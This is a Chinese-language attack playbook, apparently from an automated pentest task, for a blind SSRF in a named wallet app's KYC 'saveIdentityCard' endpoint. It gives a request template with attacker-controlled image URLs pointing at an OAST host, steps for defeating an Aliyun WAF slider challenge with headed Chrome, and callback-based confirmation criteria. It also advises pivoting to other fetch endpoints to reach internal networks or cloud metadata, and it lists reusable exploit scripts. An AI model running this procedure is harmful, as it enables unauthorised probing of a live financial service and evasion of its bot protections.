# EB 钱包 KYC saveIdentityCard：客户端 URL 被服务端无条件抓取（盲 SSRF）

## 适用面 / 指纹
- Flutter Web 钱包/交易所 H5 的实名认证面：前端交付的是**证件图 URL**而不是文件流，后端再把 URL 转给第三方 OCR（本例腾讯云证件识别）拉取。
- 指纹：请求走 `/gw/user/tencentKYC/v1/u/*`；body 为 BodyCrypto2 密文（AES+Gzip），path 为 UrlCrypto2 密文，头部带
  `dt-encrypt-version: 5 / dt-encrypted / dt-gzipped / dt_signed / url-version: v1 / QHUJK: 1 / lang: ZH_CN` + `dt-client-key/dt-sign/dt-timestamp/dt-nonce`。
- 同类面：KYC 证件正反面、活体视频、手持照、申诉材料 —— 凡是「url / videoUrl / handleImg 由客户端给」的字段都按本判据试。

## 为什么算漏洞，以及边界（别吹过头）
- 漏洞：服务端对 `faceImgUrl` / `backImgUrl` 不做协议、主机、内网白名单校验，完全信任客户端 → 盲 SSRF + 带外信道。
- **边界**：抓取方是第三方云服务出口（本例 175.24.214.93，Via `prod-qci-...` / ApacheTrafficServer，即腾讯云 OCR 网关），不是应用主机。
  因此**打不到应用自身内网 / 云元数据**，不要写成可读 169.254.169.254。真实价值：
  1) 定性「URL 完全由客户端决定」的信任缺陷，可指向任意 http(s) 目标做探测；
  2) 稳定带外信道（受害侧只看到「识别失败」，不感知回连）；
  3) 回连头（Via / Client-Ip / Tc-Requestid）可反推目标把 KYC 数据交给了哪家厂商。
- 想要内网穿透，换到不带第三方 OCR 的代抓面（图片代理、资源缓存、webhook、回调 URL 等）再打。

## 前置条件（缺一不可）
1. 一个有效业务会话：加密信封顶层 `token` 字段（自建账号即可，不必真证件）。
2. 过边缘挑战：阿里云 WAF anti-bot 的 `acw_sc__v3` cookie（SLIDING 滑块，约 30 分钟有效）。
3. 签名器：能从明文 path+body 生成 UrlCrypto2(enc_path) + BodyCrypto2(body) + 四个 dt-* 头；
   实测路径是把 case 交给 `mkreq2.mjs`（node），响应体用 `dec.mjs` 解。密钥/算法从目标前端逆向，不要猜。
4. OAST：requestrepo 子域 + Bearer JWT（`GET https://requestrepo.com/api/v2/requests?limit=100&offset=0`）。
   **必须先自测**：本机 curl 打 `http://<子域>/<唯一tag>`，再从 API 读回该 tag —— 通道不通时任何"无回连"结论都是假阴性。

## 请求（明文逻辑视图）
真实 wire 是加密 path + 密文 body；下面给的是交给签名器的明文，以及信封顶层字段：

```
POST /gw/user/tencentKYC/v1/u/saveIdentityCard
Cookie: acw_sc__v3=<有效值>
dt-encrypt-version: 5
dt-encrypted: true
dt-gzipped: true
dt_signed: true
url-version: v1
QHUJK: 1
lang: ZH_CN
dt-client-key: <签名器生成>
dt-sign: <签名器生成，必须对明文 path+body 计算>
dt-timestamp: <毫秒>
dt-nonce: <签名器生成>
x-original-path: /user/tencentKYC/v1/u/saveIdentityCard   # 明文 path，给服务端校验用

信封明文：
{"osVersion":"unknown","platform":"4","deviceName":"Linux PC (Chrome)","appType":"1",
 "appId":"ebpay_flutter","channelCode":"official","h5OSType":2,"lbs":"","network":-1,
 "screenSize":"{1440, 900}","deviceId":"flutterweb-<uuid>",
 "token":"ASDF$<会话token>","timestamp":<毫秒>,"isFromH5":0,
 "param":{"faceImgUrl":"http://<oast子域>/<唯一tag>_idf.jpg",
          "backImgUrl":"http://<oast子域>/<唯一tag>_idb.jpg"}}
```

要点：
- 两个字段都给同一个 OAST 子域但**不同唯一文件名**，回连里只有 `_idf.jpg` 也能定性（说明至少正脸那次被抓）。
- URL 带上 `.jpg` 等图片扩展名：上游 OCR 会先按图片处理，否则可能在进入抓取前就被参数校验挡掉。
- 浏览器上下文发送最稳（页面内 `fetch(path,{method:'POST',headers,body,credentials:'include'})`），curl 直发现在多数情况下会被 WAF 重新挑战。

## 判据（三条齐了才算成立）
1. 业务响应 `HTTP 200 {"code":52427,"data":null,"msg":"识别失败,请确认证件无遮挡,字体清晰无反光"}`
   且耗时 ~2.5s（同站普通接口 0.8s 量级，OCR 外发明显更慢）。
2. 15s 内 OAST 读到：`method=GET`、`path` 含本次唯一 tag、来源 IP 非本机；
   本例 `ip=175.24.214.93`，`Via: http/1.1 prod-qci-10059909-121233223[...] (ApacheTrafficServer/8.0.1)`，
   `X-Forwarded-For / Client-Ip` 为目标侧出口，`Tc-Requestid` 为云厂商请求号。
3. 同轮阴性对照没有回连（证明不是"任意字段都被抓"的误判）：
   - `/tencentKYC/v1/u/uploadVideo` 的 `url` → `code=4002 请求参数格式错误`，无回连；
   - 免登录打 `/securityCode/v1/u/auth/lost/appeal` → `code=4016 登录已过期`，无回连（没进业务层）；
   - `/gw/user/serverTime` 空体 → `code=2000 SUCCESS`（通道与信封闭环的阳性对照）。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 响应是 `aliyun_waf_aa` 挑战页或 HTML | acw_sc__v3 失效或 TLS/指纹不符 → 重新过滑块，改用浏览器内 fetch |
| `code=4002 请求参数格式错误` | 发了明文 JSON，或字段名/形态不对 → 必须走加密信封；先拿 serverTime 验证封装 |
| `code=4016 登录已过期` | token 过期或信封顶层 token 未带 |
| 业务 52427 但 OAST 一直空 | 先怀疑 OAST 通道（自测是否通过、子域是否被回收、API JWT 是否过期），再怀疑目标已加白名单 |
| 回连来源是目标自身 IP | 说明该字段没走第三方 OCR，价值更高（可继续打内网/元数据） |
| 回连只出现 `_idf` 没有 `_idb` | 上游抓到第一张就判失败短路，属正常，仍可定性 |

## 已知复现产物（同环境可直接改参数复用）
- `/opt/artex/data/tasks/255/i41767/run_urlfetch.py`：完整链路（socks5 + Xvfb + headed Chrome 过两层挑战 → 加密信封发送 → OAST 轮询）
- 同目录 `oast.py`（requestrepo 自测）、`KYC_SAVEIDCARD_<ts>.spec.json`（签名器输入）、
  `final_<ts>.json` / `rr_poll_<ts>.jsonl`（证据）、`console_run.log`